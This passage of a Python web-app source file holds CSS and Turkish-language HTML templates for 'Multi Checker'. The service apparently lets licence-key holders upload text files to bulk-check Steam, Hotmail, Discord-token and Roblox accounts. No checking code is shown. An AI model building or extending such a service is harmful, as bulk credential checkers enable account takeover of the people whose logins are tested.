    background: rgba(91,166,57,0.08);
}
.upload-zone input[type=file] {
    position: absolute; inset: 0; opacity: 0; cursor: pointer;
}
.upload-icon {
    width: 60px; height: 60px; margin: 0 auto 16px;
    border-radius: 50%;
    background: linear-gradient(135deg, rgba(102,192,244,0.2), rgba(26,159,255,0.1));
    border: 1px solid rgba(102,192,244,0.3);
    display: flex; align-items: center; justify-content: center;
    color: var(--st-blue);
}
.upload-icon svg { width: 28px; height: 28px; }
.upload-text {
    font-size: 16px; color: #fff;
    font-weight: 700; margin-bottom: 6px;
    font-family: 'Bebas Neue', 'Anton', sans-serif;
    letter-spacing: 0.1em; text-transform: uppercase;
}
.upload-hint {
    font-size: 12px; color: var(--text-dim);
    font-family: 'JetBrains Mono', monospace;
}
.upload-filename {
    display: none;
    margin-top: 16px;
    padding: 10px 16px;
    background: rgba(102,192,244,0.1);
    border: 1px solid rgba(102,192,244,0.3);
    border-radius: 3px;
    font-family: 'JetBrains Mono', monospace;
    font-size: 12px; color: var(--st-blue);
    font-weight: 600; word-break: break-all;
}
.btn-red {
    width: 100%; margin-top: 20px;
    padding: 16px;
    background: linear-gradient(180deg, #66c0f4 0%, #1a9fff 100%);
    color: #0e1217;
    border: none; border-radius: 3px;
    font-family: 'Bebas Neue', 'Anton', sans-serif;
    font-size: 18px; font-weight: 400;
    letter-spacing: 0.15em;
    cursor: pointer;
    transition: all 0.2s;
    text-transform: uppercase;
}
.btn-red:hover:not(:disabled) { transform: translateY(-2px); box-shadow: 0 8px 30px rgba(26,159,255,0.6); }
.btn-red:disabled { opacity: 0.5; cursor: not-allowed; }

/* MAINTENANCE PAGE */
.nf-maintenance-page {
    min-height: calc(100vh - 72px);
    padding: 80px 5%;
    display: flex;
    flex-direction: column;
    align-items: center;
    justify-content: center;
    text-align: center;
    background:
        radial-gradient(ellipse 60% 50% at 50% 30%, rgba(245,158,11,0.15), transparent 70%),
        linear-gradient(180deg, #1b2838 0%, var(--nf-bg) 100%);
}
.maintenance-icon-big {
    font-size: 120px;
    margin-bottom: 20px;
    filter: drop-shadow(0 0 40px rgba(245,158,11,0.5));
    animation: pulse 2s ease-in-out infinite;
}
@keyframes pulse {
    0%, 100% { transform: scale(1); }
    50% { transform: scale(1.05); }
}
.maintenance-title {
    font-family: 'Anton', 'Bebas Neue', sans-serif;
    font-size: clamp(48px, 8vw, 96px);
    line-height: 1;
    background: linear-gradient(180deg, #fff 0%, #f59e0b 100%);
    -webkit-background-clip: text; -webkit-text-fill-color: transparent;
    background-clip: text;
    letter-spacing: -2px;
    text-transform: uppercase;
    margin-bottom: 16px;
}
.maintenance-sub {
    font-size: 14px;
    color: var(--text-dim);
    font-family: 'JetBrains Mono', monospace;
    margin-bottom: 40px;
    max-width: 500px;
}
.maintenance-btn {
    display: inline-flex; align-items: center; gap: 10px;
    padding: 14px 32px;
    border-radius: 3px;
    background: linear-gradient(180deg, #66c0f4, #1a9fff);
    color: #0e1217;
    font-family: 'Bebas Neue', 'Anton', sans-serif;
    font-size: 16px;
    letter-spacing: 0.15em;
    text-transform: uppercase;
    text-decoration: none;
    box-shadow: 0 4px 20px rgba(26,159,255,0.4);
    transition: all 0.2s;
}
.maintenance-btn:hover {
    transform: translateY(-2px);
    box-shadow: 0 8px 30px rgba(26,159,255,0.6);
}

/* LOGIN */
.nf-login-page {
    min-height: 100vh;
    display: flex; flex-direction: column;
    background:
        linear-gradient(180deg, rgba(14,18,23,0.85) 0%, rgba(14,18,23,0.5) 30%, rgba(14,18,23,0.95) 100%),
        radial-gradient(ellipse 80% 60% at 50% 40%, rgba(26,159,255,0.2), transparent 70%),
        #0e1217;
    padding: 24px;
}
.nf-login-header { padding: 20px 4%; }
.nf-login-logo {
    display: flex; align-items: center; gap: 12px;
    font-family: 'Anton', 'Bebas Neue', sans-serif;
    font-size: 38px;
    background: linear-gradient(135deg, #66c0f4, #1a9fff);
    -webkit-background-clip: text; -webkit-text-fill-color: transparent;
    background-clip: text;
    letter-spacing: -1px; line-height: 1;
}
.nf-login-logo svg { width: 40px; height: 40px; fill: var(--st-blue); }
.nf-login-logo span { color: #fff; font-size: 22px; letter-spacing: 2px; margin-left: 8px; -webkit-text-fill-color: #fff; }
.nf-login-box {
    flex: 1; display: flex; align-items: center; justify-content: center;
    padding: 20px;
}
.nf-login-card {
    width: 100%; max-width: 460px;
    background: linear-gradient(180deg, rgba(27,40,56,0.7), rgba(23,26,33,0.9));
    border-radius: 6px;
    padding: 52px;
    border: 1px solid var(--border-strong);
    box-shadow: 0 40px 100px -20px rgba(0,0,0,0.9);
    position: relative;
}
.nf-login-card::before {
    content: ''; position: absolute;
    top: 0; left: 0; right: 0; height: 2px;
    background: linear-gradient(90deg, transparent, var(--st-blue), transparent);
    border-radius: 6px 6px 0 0;
}
.nf-login-title {
    font-family: 'Bebas Neue', 'Anton', sans-serif;
    font-size: 36px; color: #fff;
    margin-bottom: 8px;
    letter-spacing: 0.05em;
    line-height: 1; text-transform: uppercase;
}
.nf-login-sub {
    font-size: 13px; color: var(--text-dim);
    margin-bottom: 32px;
    font-family: 'JetBrains Mono', monospace;
}
.nf-field { margin-bottom: 20px; }
.nf-field-label {
    display: block;
    font-size: 10px; font-weight: 700;
    letter-spacing: 0.15em;
    color: var(--st-blue);
    text-transform: uppercase;
    margin-bottom: 10px;
    font-family: 'JetBrains Mono', monospace;
}
.nf-field input {
    width: 100%; padding: 16px 20px;
    background: rgba(14,18,23,0.9);
    border: 1px solid var(--border-strong);
    border-radius: 3px;
    color: #fff; font-size: 15px;
    transition: all 0.2s;
}
.nf-field input:focus {
    outline: none;
    border-color: var(--st-blue);
    box-shadow: 0 0 0 3px rgba(102,192,244,0.15);
}
.nf-field input::placeholder { color: var(--text-muted); }
.nf-field .key-input {
    font-family: 'JetBrains Mono', monospace;
    letter-spacing: 0.15em;
    text-align: center;
    font-weight: 700;
}
.nf-captcha {
    display: flex; align-items: center; gap: 12px;
    background: rgba(14,18,23,0.9);
    border: 1px solid var(--border-strong);
    border-radius: 3px;
    padding: 6px 6px 6px 20px;
}
.nf-captcha-q {
    font-family: 'JetBrains Mono', monospace;
    font-size: 22px; font-weight: 800;
    color: var(--st-blue);
    letter-spacing: 0.2em; flex: 1;
    user-select: none;
}
.nf-captcha input {
    width: 90px; padding: 12px !important;
    background: rgba(0,0,0,0.5) !important;
    text-align: center;
    font-family: 'JetBrains Mono', monospace !important;
    font-size: 16px !important;
    font-weight: 700 !important;
}
.btn-nf-login {
    width: 100%; padding: 16px;
    margin-top: 8px;
    background: linear-gradient(180deg, #66c0f4 0%, #1a9fff 100%);
    color: #0e1217;
    border: none; border-radius: 3px;
    font-family: 'Bebas Neue', 'Anton', sans-serif;
    font-size: 20px; font-weight: 400;
    letter-spacing: 0.15em;
    cursor: pointer;
    text-transform: uppercase;
    box-shadow: 0 4px 20px rgba(26,159,255,0.4);
    transition: all 0.2s;
}
.btn-nf-login:hover { transform: translateY(-2px); box-shadow: 0 8px 30px rgba(26,159,255,0.6); }
.nf-session-note {
    text-align: center;
    font-size: 11px; color: var(--text-muted);
    margin-top: 20px;
    font-family: 'JetBrains Mono', monospace;
}
.nf-found-r {
    display: block; text-align: center;
    font-size: 12px; color: var(--text-dim);
    margin-top: 20px;
    font-family: 'JetBrains Mono', monospace;
    font-weight: 600;
}
.nf-found-r:hover { color: var(--st-blue); }

/* FLASH */
.nf-flash {
    padding: 14px 18px; border-radius: 3px;
    margin-bottom: 20px;
    font-size: 13px; font-weight: 500;
}
.nf-flash.error { background: rgba(229,9,20,0.12); border: 1px solid rgba(229,9,20,0.4); color: #ff6b6b; }
.nf-flash.info { background: rgba(102,192,244,0.1); border: 1px solid rgba(102,192,244,0.3); color: var(--st-blue); }

/* FOUNDER */
.nf-founder-page {
    min-height: 100vh;
    display: flex;
    background:
        radial-gradient(ellipse 60% 50% at 50% 30%, rgba(26,159,255,0.15), transparent 70%),
        linear-gradient(180deg, #1b2838 0%, #0e1217 100%);
    padding: 40px 24px;
    align-items: center; justify-content: center;
}
.nf-founder-card {
    width: 100%; max-width: 780px;
    background: linear-gradient(180deg, rgba(27,40,56,0.85), rgba(23,26,33,0.95));
    border-radius: 6px;
    padding: 48px;
    border: 1px solid var(--border-strong);
    border-top: 3px solid var(--st-blue);
    box-shadow: 0 30px 80px -20px rgba(0,0,0,0.9);
}
.nf-founder-title {
    font-family: 'Anton', 'Bebas Neue', sans-serif;
    font-size: 46px;
    background: linear-gradient(135deg, #66c0f4 0%, #1a9fff 100%);
    -webkit-background-clip: text; -webkit-text-fill-color: transparent;
    background-clip: text;
    text-transform: uppercase;
    margin-bottom: 8px; line-height: 1;
    letter-spacing: -1px;
}
.nf-founder-sub {
    font-size: 13px; color: var(--text-dim);
    margin-bottom: 32px;
    font-family: 'JetBrains Mono', monospace;
}
.nf-key-display {
    background: linear-gradient(135deg, rgba(102,192,244,0.15), rgba(14,18,23,0.6));
    border: 1px solid rgba(102,192,244,0.4);
    border-radius: 4px;
    padding: 26px; text-align: center;
    margin-top: 24px;
}
.nf-key-display .k-label {
    font-size: 10px; font-weight: 800;
    letter-spacing: 0.3em; color: var(--st-blue);
    text-transform: uppercase;
    margin-bottom: 12px;
    font-family: 'JetBrains Mono', monospace;
}
.nf-key-display .k-value {
    font-family: 'JetBrains Mono', monospace;
    font-size: 26px; font-weight: 800;
    color: #fff; letter-spacing: 0.15em;
    word-break: break-all;
}
.nf-key-display .k-meta {
    font-size: 12px; color: var(--text-dim);
    margin-top: 12px;
    font-family: 'JetBrains Mono', monospace;
}
.nf-key-item {
    background: linear-gradient(180deg, rgba(27,40,56,0.6), rgba(23,26,33,0.8));
    border: 1px solid var(--border);
    border-left: 3px solid transparent;
    border-radius: 4px;
    padding: 14px 18px;
    margin-bottom: 8px;
    display: flex; align-items: center; gap: 12px;
    transition: all 0.2s;
}
.nf-key-item:hover {
    border-left-color: var(--st-blue);
    transform: translateX(2px);
}
.nf-key-item.revoked { opacity: 0.5; }
.nf-key-item .ki-info { flex: 1; min-width: 0; }
.nf-key-item .ki-code {
    font-family: 'JetBrains Mono', monospace;
    font-size: 13px; font-weight: 800;
    color: var(--st-blue);
}
.nf-key-item.revoked .ki-code { color: var(--text-muted); text-decoration: line-through; }
.nf-key-item .ki-meta {
    font-size: 11px; color: var(--text-muted);
    margin-top: 3px;
    font-family: 'JetBrains Mono', monospace;
}
.nf-badge {
    font-size: 10px; font-weight: 800;
    padding: 5px 10px; border-radius: 2px;
    text-transform: uppercase;
    letter-spacing: 0.1em;
    white-space: nowrap;
    font-family: 'JetBrains Mono', monospace;
}
.nf-badge.active { background: rgba(70,211,105,0.15); color: var(--success); border: 1px solid rgba(70,211,105,0.3); }
.nf-badge.revoked { background: rgba(128,128,128,0.15); color: var(--text-muted); border: 1px solid rgba(128,128,128,0.2); }
.nf-badge.expired { background: rgba(229,9,20,0.15); color: #ff6b6b; border: 1px solid rgba(229,9,20,0.3); }
.nf-badge.inf { background: rgba(102,192,244,0.15); color: var(--st-blue); border: 1px solid rgba(102,192,244,0.3); }

.nf-stats-row {
    display: grid; grid-template-columns: repeat(4, 1fr);
    gap: 12px; margin-bottom: 24px;
}
.nf-mini-stat {
    background: linear-gradient(180deg, rgba(27,40,56,0.7), rgba(23,26,33,0.9));
    border: 1px solid var(--border);
    border-top: 3px solid var(--text-muted);
    border-radius: 4px;
    padding: 16px; text-align: center;
}
.nf-mini-stat.active { border-top-color: var(--success); }
.nf-mini-stat.expired { border-top-color: var(--nf-red); }
.nf-mini-stat.revoked { border-top-color: var(--text-muted); }
.nf-mini-stat-value {
    font-family: 'Anton', 'Bebas Neue', sans-serif;
    font-size: 34px; color: #fff;
    line-height: 1; margin-bottom: 6px;
}
.nf-mini-stat.active .nf-mini-stat-value { color: var(--success); }
.nf-mini-stat.expired .nf-mini-stat-value { color: var(--nf-red); }
.nf-mini-stat.revoked .nf-mini-stat-value { color: var(--text-muted); }
.nf-mini-stat-label {
    font-size: 9px; font-weight: 700;
    letter-spacing: 0.15em; color: var(--text-dim);
    text-transform: uppercase;
    font-family: 'JetBrains Mono', monospace;
}
.nf-search-wrap { margin-bottom: 14px; }
.nf-search {
    width: 100%; padding: 14px 20px;
    background: rgba(14,18,23,0.9);
    border: 1px solid var(--border-strong);
    border-radius: 3px;
    color: #fff; font-size: 14px;
    transition: all 0.2s;
}
.nf-search:focus { outline: none; border-color: var(--st-blue); }
.nf-bulk-actions {
    display: flex; gap: 8px;
    margin-bottom: 20px;
    flex-wrap: wrap;
}
.nf-bulk-btn {
    padding: 10px 14px;
    background: rgba(102,192,244,0.05);
    border: 1px solid var(--border-strong);
    border-radius: 3px;
    color: var(--st-blue);
    font-size: 10px; font-weight: 700;
    cursor: pointer;
    font-family: 'JetBrains Mono', monospace;
    text-decoration: none;
    display: inline-flex; align-items: center; gap: 6px;
    text-transform: uppercase;
    transition: all 0.2s;
}
.nf-bulk-btn:hover { background: rgba(102,192,244,0.15); border-color: var(--st-blue); }
.nf-bulk-btn.danger { color: #ff6b6b; border-color: rgba(229,9,20,0.3); background: rgba(229,9,20,0.05); }
.nf-bulk-btn.danger:hover { background: var(--nf-red); border-color: var(--nf-red); color: #fff; }
.nf-key-actions {
    display: flex; gap: 4px;
    margin-left: 8px;
    flex-shrink: 0;
}
.nf-icon-btn {
    width: 32px; height: 32px;
    border-radius: 3px;
    border: 1px solid var(--border-strong);
    background: rgba(102,192,244,0.05);
    color: var(--st-blue);
    cursor: pointer;
    display: flex; align-items: center; justify-content: center;
    font-size: 14px;
    transition: all 0.2s;
}
.nf-icon-btn:hover { background: rgba(102,192,244,0.15); border-color: var(--st-blue); color: #fff; }
.nf-icon-btn.warn:hover { background: rgba(245,158,11,0.15); border-color: var(--warning); color: var(--warning); }
.nf-icon-btn.danger:hover { background: var(--nf-red); border-color: var(--nf-red); color: #fff; }
.nf-toast {
    position: fixed;
    bottom: 30px; left: 50%;
    transform: translateX(-50%) translateY(100px);
    background: linear-gradient(180deg, #66c0f4, #1a9fff);
    color: #0e1217;
    padding: 12px 26px;
    border-radius: 3px;
    font-size: 12px; font-weight: 800;
    box-shadow: 0 10px 40px rgba(26,159,255,0.6);
    z-index: 99999;
    transition: transform 0.3s cubic-bezier(0.16, 1, 0.3, 1);
    letter-spacing: 0.08em;
    font-family: 'JetBrains Mono', monospace;
    text-transform: uppercase;
}
.nf-toast.show { transform: translateX(-50%) translateY(0); }

/* RESULT */
.nf-result-page {
    min-height: 100vh;
    display: flex; flex-direction: column;
    align-items: center; justify-content: center;
    padding: 40px 24px;
    background:
        radial-gradient(ellipse 60% 50% at 50% 30%, rgba(26,159,255,0.18), transparent 70%),
        linear-gradient(180deg, #1b2838 0%, #0e1217 100%);
}
.nf-result-card {
    width: 100%; max-width: 580px;
    background: linear-gradient(180deg, rgba(27,40,56,0.85), rgba(23,26,33,0.95));
    border-radius: 6px;
    padding: 52px;
    border: 1px solid var(--border-strong);
    text-align: center;
    box-shadow: 0 40px 100px -20px rgba(0,0,0,0.9);
}
.nf-result-icon {
    width: 92px; height: 92px;
    margin: 0 auto 26px;
    border-radius: 50%;
    background: linear-gradient(135deg, #66c0f4, #1a9fff);
    display: flex; align-items: center; justify-content: center;
    font-size: 48px;
    color: #0e1217;
}
.nf-result-title {
    font-family: 'Anton', 'Bebas Neue', sans-serif;
    font-size: 46px; color: #fff;
    text-transform: uppercase;
    margin-bottom: 10px;
    line-height: 1;
    background: linear-gradient(180deg, #fff 0%, #66c0f4 100%);
    -webkit-background-clip: text; -webkit-text-fill-color: transparent;
    background-clip: text;
}
.nf-result-sub {
    font-size: 13px; color: var(--text-dim);
    margin-bottom: 32px;
    font-family: 'JetBrains Mono', monospace;
}
.nf-stats {
    display: grid; grid-template-columns: 1fr 1fr;
    gap: 12px; margin-bottom: 28px;
}
.nf-stat {
    background: rgba(14,18,23,0.6);
    border: 1px solid var(--border-strong);
    border-radius: 4px;
    padding: 22px; text-align: center;
}
.nf-stat-label {
    font-size: 10px; font-weight: 700;
    letter-spacing: 0.15em; color: var(--st-blue);
    text-transform: uppercase;
    margin-bottom: 8px;
    font-family: 'JetBrains Mono', monospace;
}
.nf-stat-value {
    font-family: 'Anton', 'Bebas Neue', sans-serif;
    font-size: 42px; color: #fff;
    line-height: 1;
}
.nf-stat-value.green { color: var(--success); }
.btn-nf-download {
    width: 100%; padding: 18px;
    background: linear-gradient(180deg, #66c0f4 0%, #1a9fff 100%);
    color: #0e1217;
    border: none; border-radius: 3px;
    font-family: 'Bebas Neue', 'Anton', sans-serif;
    font-size: 18px; font-weight: 400;
    cursor: pointer;
    text-decoration: none;
    display: flex; align-items: center; justify-content: center; gap: 10px;
    letter-spacing: 0.15em;
    text-transform: uppercase;
    box-shadow: 0 4px 20px rgba(26,159,255,0.4);
    transition: all 0.2s;
}
.btn-nf-download:hover { transform: translateY(-2px); }
.nf-result-back {
    display: block; margin-top: 20px;
    font-size: 12px; color: var(--text-dim);
    font-family: 'JetBrains Mono', monospace;
    font-weight: 600;
}
.nf-result-back:hover { color: var(--st-blue); }

/* SPINNER */
.nf-spinner-page {
    min-height: 100vh;
    display: flex; align-items: center; justify-content: center;
    background:
        radial-gradient(ellipse 60% 50% at 50% 50%, rgba(26,159,255,0.15), transparent 70%),
        linear-gradient(180deg, #1b2838 0%, #0e1217 100%);
    flex-direction: column; gap: 24px; padding: 24px;
}
.nf-spinner {
    width: 64px; height: 64px;
    border: 4px solid rgba(102,192,244,0.15);
    border-top-color: var(--st-blue);
    border-right-color: var(--st-blue-dark);
    border-radius: 50%;
    animation: nfSpin 1s linear infinite;
}
@keyframes nfSpin { to { transform: rotate(360deg); } }
.nf-spinner-text {
    font-family: 'Bebas Neue', 'Anton', sans-serif;
    font-size: 30px;
    color: #fff;
    letter-spacing: 0.2em;
    text-transform: uppercase;
}
.nf-spinner-sub {
    font-size: 12px; color: var(--text-dim);
    font-family: 'JetBrains Mono', monospace;
}

/* CONFETTI */
.confetti { position: fixed; inset: 0; pointer-events: none; z-index: 9997; overflow: hidden; }
.confetti-piece {
    position: absolute; width: 10px; height: 10px; top: -10px;
    animation: fall linear forwards;
}
@keyframes fall {
    to { transform: translateY(100vh) rotate(720deg); opacity: 0; }
}

/* RESPONSIVE */
@media (max-width: 900px) {
    .nf-header { gap: 14px; padding: 12px 4%; }
    .nf-logo { font-size: 20px; }
    .nf-logo span { font-size: 12px; }
    .nf-logo svg { width: 22px; height: 22px; }
    .nf-nav { font-size: 12px; overflow-x: auto; scrollbar-width: none; }
    .nf-nav::-webkit-scrollbar { display: none; }
    .nf-nav a { padding: 6px 10px; }
    .nf-user-info { display: none; }
    .nf-hero { min-height: 60vh; padding: 40px 5% 60px; }
    .hero-title { font-size: clamp(42px, 11vw, 72px); }
    .nf-card { flex: 0 0 260px; }
    .nf-login-card { padding: 40px 32px; }
    .nf-login-title { font-size: 28px; }
    .nf-login-logo { font-size: 28px; }
    .nf-login-logo svg { width: 30px; height: 30px; }
    .nf-login-logo span { font-size: 16px; }
    .nf-detail { padding: 40px 5%; }
    .nf-detail-form { padding: 24px; }
    .nf-founder-card { padding: 32px 24px; }
    .nf-founder-title { font-size: 36px; }
    .nf-key-display .k-value { font-size: 18px; }
    .nf-stats-row { grid-template-columns: 1fr 1fr; }
    .intro-m { font-size: 160px; }
    .intro-bar { width: 120px; }
    .intro-word { font-size: 24px; }
    .maintenance-icon-big { font-size: 80px; }
}
@media (max-width: 500px) {
    .nf-nav { display: none; }
    .nf-stats { grid-template-columns: 1fr; }
    .nf-result-title { font-size: 36px; }
    .nf-detail-title { font-size: 42px; }
    .nf-key-item { flex-wrap: wrap; }
    .nf-key-actions { margin-left: 0; margin-top: 8px; width: 100%; }
    .intro-m { font-size: 120px; }
    .intro-bar { width: 80px; }
    .intro-word { font-size: 18px; letter-spacing: 0.3em; }
    .maintenance-icon-big { font-size: 60px; }
}
</style>
"""

# ==================== INTRO + HEADER ====================
INTRO = """
<div class="nf-intro" id="nfIntro">
    <div class="intro-stage">
        <div class="intro-bar intro-bar-l"></div>
        <div class="intro-m">M</div>
        <div class="intro-bar intro-bar-r"></div>
        <div class="intro-word">Multi Checker</div>
    </div>
</div>
<script>
(function() {
    var intro = document.getElementById('nfIntro');
    if (!intro) return;
    if (sessionStorage.getItem('nfIntroPlayed')) { intro.remove(); return; }
    sessionStorage.setItem('nfIntroPlayed', '1');
    setTimeout(function() { intro.remove(); }, 4000);
})();
</script>
"""

HEAD = """<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>{{ title }} — Multi Checker</title>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Anton&family=Bebas+Neue&family=Inter:wght@400;500;600;700;800&family=JetBrains+Mono:wght@500;700;800&display=swap" rel="stylesheet">
""" + STYLE

HEADER_TEMPLATE = """
<header class="nf-header" id="nfHeader">
    <a href="/dashboard" class="nf-logo">
        """ + STEAM_LOGO + """
        <span>MULTI CHECKER</span>
    </a>
    <nav class="nf-nav">
        <a href="/dashboard" {% if active=='home' %}class="active"{% endif %}>Ana Sayfa</a>
        <a href="/dashboard/steam" {% if active=='steam' %}class="active"{% endif %}>Steam</a>
        <a href="/dashboard/hotmail" {% if active=='hotmail' %}class="active"{% endif %}>Hotmail</a>
        <a href="/dashboard/discord" {% if active=='discord' %}class="active"{% endif %}>Discord</a>
        <a href="/dashboard/roblox" {% if active=='roblox' %}class="active"{% endif %}>Roblox <span style="font-size:9px;color:var(--warning);margin-left:4px;">🔧</span></a>
    </nav>
    <div class="nf-user">
        <div class="nf-user-avatar" style="background:linear-gradient(135deg, {{ avatar_color }}, {{ avatar_color }}cc);">{{ key_initial }}</div>
        <div class="nf-user-info">
            <strong>KULLANICI</strong>
            <span>{{ time_left }}</span>
        </div>
        <a href="/logout" class="nf-logout">ÇIKIŞ</a>
    </div>
</header>
<script>
window.addEventListener('scroll', function() {
    var h = document.getElementById('nfHeader');
    if (!h) return;
    if (window.scrollY > 30) h.classList.add('solid');
    else h.classList.remove('solid');
});
</script>
"""

# ==================== LOGIN ====================
LOGIN_HTML = """<!DOCTYPE html>
<html lang="tr">
<head>""" + HEAD + """</head>
<body>
""" + INTRO + """
<div class="nf-login-page">
    <div class="nf-login-header">
        <div class="nf-login-logo">
            """ + STEAM_LOGO + """
            <span>MULTI CHECKER</span>
        </div>
    </div>
    <div class="nf-login-box">
        <div class="nf-login-card">
            <h1 class="nf-login-title">Giriş Yap</h1>
            <p class="nf-login-sub">// key ile hesabına giriş yap</p>

            {% with msgs = get_flashed_messages(with_categories=true) %}
              {% for cat, m in msgs %}
                <div class="nf-flash {{ cat }}">{% if cat=='error' %}⚠️{% else %}ℹ️{% endif %} {{ m }}</div>
              {% endfor %}
            {% endwith %}

            <form method="POST" action="/login">
                <div class="nf-field">
                    <label class="nf-field-label">Hesap Key</label>
                    <input type="text" name="api_key" class="key-input" placeholder="XXXXXXXXXXXXXXXX" required autocomplete="off">
                </div>
                <div class="nf-field">
                    <label class="nf-field-label">Robot Doğrulaması</label>
                    <div class="nf-captcha">
                        <span class="nf-captcha-q">{{ captcha_q }}</span>
                        <input type="text" name="captcha" placeholder="?" required autocomplete="off">
                    </div>
                </div>
                <button type="submit" class="btn-nf-login">GİRİŞ YAP</button>
            </form>

            <div class="nf-session-note">🔒 30 gün boyunca tanınacaksın</div>
            <a href="/founder" class="nf-found-r">Kurucu Girişi →</a>
        </div>
    </div>
</div>
</body>
</html>"""

# ==================== DASHBOARD ====================
DASHBOARD_HOME = """
<section class="nf-hero">
    <div class="hero-bg"></div>
    <div class="hero-content">
        <div class="hero-badge">ÖNE ÇIKAN</div>
        <h1 class="hero-title">Multi Checker</h1>
        <p class="hero-desc">Güçlü doğrulama araçları tek çatı altında. Steam, Hotmail ve Discord hesaplarını saniyeler içinde kontrol et.</p>
        <div class="hero-meta">
            <span class="match">%99 EŞLEŞME</span>
            <span>2024</span>
            <span class="tag">HD</span>
            <span class="tag">3 MODÜL</span>
        </div>
        <div class="hero-buttons">
            <a href="/dashboard/steam" class="btn-play">""" + PLAY_ICON + """ HEMEN BAŞLA</a>
            <a href="#checkers" class="btn-info">""" + INFO_ICON + """ DAHA FAZLA</a>
        </div>
    </div>
</section>

<section class="nf-row" id="checkers">
    <div class="row-head">
        <h2 class="row-title">Checkerlarımız</h2>
        <span class="row-more">TÜMÜNÜ GÖR ›</span>
    </div>
    <div class="row-track">
        <a href="/dashboard/steam" class="nf-card">
            <div class="nf-card-thumb steam">""" + STEAM_LOGO + """</div>
            <div class="nf-card-label">
                <div class="nf-card-label-title">Steam</div>
                <div class="nf-card-label-sub">Hesap Doğrulama</div>
            </div>
            <div class="nf-card-play">""" + PLAY_ICON + """</div>
            <div class="nf-card-hover">
                <div class="nf-card-hover-title">Steam Checker</div>
                <div class="nf-card-actions">
                    <div class="card-action-btn card-action-play">""" + PLAY_ICON + """</div>
                    <div class="card-action-btn">""" + INFO_ICON + """</div>
                </div>
                <div class="nf-card-meta-line">
                    <span class="match">%98 EŞLEŞME</span>
                    <span class="tag">HIZLI</span>
                    <span class="tag">GÜVENLİ</span>
                </div>
            </div>
        </a>
        <a href="/dashboard/hotmail" class="nf-card">
            <div class="nf-card-thumb hotmail">""" + OUTLOOK_LOGO + """</div>
            <div class="nf-card-label">
                <div class="nf-card-label-title">Hotmail</div>
                <div class="nf-card-label-sub">IMAP Doğrulama</div>
            </div>
            <div class="nf-card-play">""" + PLAY_ICON + """</div>
            <div class="nf-card-hover">
                <div class="nf-card-hover-title">Hotmail Checker</div>
                <div class="nf-card-actions">
                    <div class="card-action-btn card-action-play">""" + PLAY_ICON + """</div>
                    <div class="card-action-btn">""" + INFO_ICON + """</div>
                </div>
                <div class="nf-card-meta-line">
                    <span class="match">%97 EŞLEŞME</span>
                    <span class="tag">IMAP</span>
                    <span class="tag">HIZLI</span>
                </div>
            </div>
        </a>
        <a href="/dashboard/discord" class="nf-card">
            <div class="nf-card-thumb discord">""" + DISCORD_LOGO + """</div>
            <div class="nf-card-label">
                <div class="nf-card-label-title">Discord</div>
                <div class="nf-card-label-sub">Token Doğrulama</div>
            </div>
            <div class="nf-card-play">""" + PLAY_ICON + """</div>
            <div class="nf-card-hover">
                <div class="nf-card-hover-title">Discord Checker</div>
                <div class="nf-card-actions">
                    <div class="card-action-btn card-action-play">""" + PLAY_ICON + """</div>
                    <div class="card-action-btn">""" + INFO_ICON + """</div>
                </div>
                <div class="nf-card-meta-line">
                    <span class="match">%99 EŞLEŞME</span>
                    <span class="tag">TOKEN</span>
                    <span class="tag">BİLGİ</span>
                </div>
            </div>
        </a>
        <div class="nf-card maintenance">
            <div class="maintenance-badge">🔧 BAKIMDA</div>
            <div class="nf-card-thumb roblox">""" + ROBLOX_LOGO + """</div>
            <div class="nf-card-label">
                <div class="nf-card-label-title">Roblox</div>
                <div class="nf-card-label-sub" style="color:var(--warning);">Bakımda</div>
            </div>
            <div class="nf-card-hover">
                <div class="nf-card-hover-title">Roblox Checker</div>
                <div class="nf-card-meta-line">
                    <span style="color:var(--warning);">🔧 BAKIMDA</span>
                    <span class="tag">YAKINDA</span>
                </div>
            </div>
        </div>
    </div>
</section>
"""

DASHBOARD_LAYOUT = """<!DOCTYPE html>
<html lang="tr">
<head>""" + HEAD + """</head>
<body>
""" + INTRO + HEADER_TEMPLATE + """
<main class="nf-main">{{ content|safe }}</main>
</body>
</html>"""

# ==================== CHECKER PAGE ====================
CHECKER_TEMPLATE = """
<section class="nf-detail">
    <div class="nf-detail-badge">CHECKER</div>
    <h1 class="nf-detail-title">{{ name }}</h1>
    <p class="nf-detail-desc">{{ desc }}</p>

    <div class="nf-detail-form">
        <form method="POST" action="{{ action }}" enctype="multipart/form-data" id="form">
            <label class="nf-detail-form-label">📁 {{ file_label }}</label>
            <div class="upload-zone" id="drop">
                <input type="file" name="file" accept=".txt" required id="fileInput">
                <div class="upload-icon">""" + UPLOAD_ICON + """</div>
                <div class="upload-text">Dosyayı sürükle veya tıkla</div>
                <div class="upload-hint">{{ format_hint }}</div>
                <div class="upload-filename" id="fname"></div>
            </div>
            <button type="submit" class="btn-red" id="submitBtn">CHECK BAŞLAT</button>
        </form>
    </div>
</section>
<script>
const fi = document.getElementById('fileInput');
const fn = document.getElementById('fname');
const form = document.getElementById('form');
const btn = document.getElementById('submitBtn');
const drop = document.getElementById('drop');
fi.addEventListener('change', () => {
    if (fi.files.length) { fn.textContent = '✓ ' + fi.files[0].name; fn.style.display = 'block'; }
});
form.addEventListener('submit', () => {
    btn.disabled = true; btn.textContent = 'İŞLENİYOR...';
});
['dragenter','dragover'].forEach(e => drop.addEventListener(e, ev => { ev.preventDefault(); drop.classList.add('dragover'); }));
['dragleave','drop'].forEach(e => drop.addEventListener(e, ev => { ev.preventDefault(); drop.classList.remove('dragover'); }));
</script>
"""

# ==================== MAINTENANCE PAGE ====================
MAINTENANCE_CONTENT = """
<section class="nf-maintenance-page">
    <div class="nf-detail-badge warning">🔧 BAKIMDA</div>
    <div class="maintenance-icon-big">🔧</div>
    <h1 class="maintenance-title">Roblox Checker</h1>
    <p class="maintenance-sub">
        // bu modül şu anda bakım altında<br>
        // kısa süre içinde tekrar hizmete girecek
    </p>
    <a href="/dashboard" class="maintenance-btn">← ANA SAYFAYA DÖN</a>
</section>
"""

# ==================== RESULT ====================
RESULT_PENDING = """<!DOCTYPE html>
<html lang="tr"><head>""" + HEAD + """<meta http-equiv="refresh" content="3"></head>
<body>
""" + INTRO + """
<div class="nf-spinner-page">
    <div class="nf-spinner"></div>
    <div class="nf-spinner-text">KONTROL EDİLİYOR</div>
